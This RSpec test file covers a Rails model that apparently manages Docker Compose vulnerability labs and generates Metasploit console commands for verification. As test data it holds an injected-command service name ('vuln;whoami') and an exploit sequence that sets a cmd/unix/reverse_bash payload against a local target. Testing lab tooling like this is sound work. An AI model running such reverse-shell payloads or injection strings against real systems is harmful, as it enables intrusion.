require "rails_helper"
require "fileutils"

RSpec.describe Lab do
  before do
    @root = Dir.mktmpdir("lab-model", Rails.root.join("tmp"))
    @directory = File.join(@root, "breeze")
    FileUtils.mkdir_p(@directory)
    File.write(File.join(@directory, "docker-compose.yml"), "services: {}\n")
    allow(Labs::PathPolicy).to receive(:root).and_return(File.realpath(@root))
  end

  after do
    FileUtils.remove_entry(@root) if @root && File.exist?(@root)
  end

  def build_lab(attributes = {})
    described_class.new({
      name: "Breeze verification",
      working_directory: @directory,
      compose_files_text: "docker-compose.yml"
    }.merge(attributes))
  end

  it "saves a Compose lab inside the configured lab root" do
    lab = build_lab

    expect(lab).to be_valid
    expect(lab.project_name).to eq("breeze-verification")
    expect(lab.compose_files).to eq([ "docker-compose.yml" ])
  end

  it "rejects a directory outside the configured lab root" do
    lab = build_lab(working_directory: File.dirname(@root))

    expect(lab).not_to be_valid
    expect(lab.errors[:working_directory].join).to match(/outside MEGASPLOIT_LABS_ROOT/)
  end

  it "rejects a missing Compose file" do
    lab = build_lab(compose_files_text: "missing.yml")

    expect(lab).not_to be_valid
    expect(lab.errors[:compose_files_text].join).to match(/does not exist/)
  end

  it "rejects an invalid managed service name" do
    lab = build_lab(services_text: "vuln;whoami")

    expect(lab).not_to be_valid
    expect(lab.errors[:services_text]).to include("contains an invalid Compose service name")
  end

  it "generates msfconsole commands from the saved preset and target" do
    lab = build_lab(
      verification_module: "exploit/linux/http/example",
      verification_options_text: "PAYLOAD=cmd/unix/reverse_bash\nLHOST=169.254.1.2\nLPORT=4447"
    )
    target = lab.lab_targets.new(name: "Vulnerable", host: "127.0.0.1", port: 18_811)

    expect(lab.console_commands(target)).to eq([
      "reload_all",
      "use exploit/linux/http/example",
      "set RHOSTS 127.0.0.1",
      "set RPORT 18811",
      "set PAYLOAD cmd/unix/reverse_bash",
      "set LHOST 169.254.1.2",
      "set LPORT 4447",
      "check",
      "run"
    ])
    expect(lab.console_commands(target, exploit: false, configure: false)).to eq([
      "set RHOSTS 127.0.0.1",
      "set RPORT 18811",
      "check"
    ])
  end

  it "uses target addresses instead of saved RHOSTS or RPORT options" do
    lab = build_lab(
      verification_module: "exploit/linux/http/example",
      verification_options_text: "RHOSTS=192.168.1.10"
    )

    expect(lab).not_to be_valid
    expect(lab.errors[:verification_options_text]).to include("gets RHOSTS and RPORT from the selected target")
  end

  it "rejects console commands in the options preset" do
    lab = build_lab(
      verification_module: "exploit/linux/http/example",
      verification_options_text: "LHOST=169.254.1.2\nsessions -K"
    )

    expect(lab).not_to be_valid
    expect(lab.errors[:verification_options_text]).to include("must contain one NAME=value option per line")
  end
end
